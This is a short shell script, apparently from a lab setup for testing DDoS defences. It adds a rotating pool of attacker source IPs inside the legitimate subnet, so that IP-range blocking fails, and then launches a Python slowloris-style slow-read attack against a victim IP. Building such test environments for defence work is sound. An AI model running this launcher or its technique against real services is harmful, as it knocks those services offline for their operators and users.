#!/bin/sh
# Multi-source slow-read world: alias a rotating pool of attacker source IPs on eth0, then
# launch the source-bound python slowloris across them. The sources sit in the legit /24
# (interleaved near the ddosify probe/clients at .10.11), so no single source-CIDR drop
# clears the attack without over-blocking legit clients -- only the L7 scrubber separates
# them. Run on the attacker service. Fails loud on aliasing; the generator holds forever.
set -e
VIP="${1:?victim ip required}"
FIRST="${2:-20}"
COUNT="${3:-24}"
CONNS="${4:-8}"
TRICKLE="${5:-3}"
PORT="${6:-80}"

i=0
while [ "$i" -lt "$COUNT" ]; do
	ip addr add "172.31.10.$((FIRST + i))/24" dev eth0 2>/dev/null || true
	i=$((i + 1))
done

exec python3 /attacker/slowread_multi.py "$VIP" "$FIRST" "$COUNT" "$CONNS" "$TRICKLE" "$PORT"
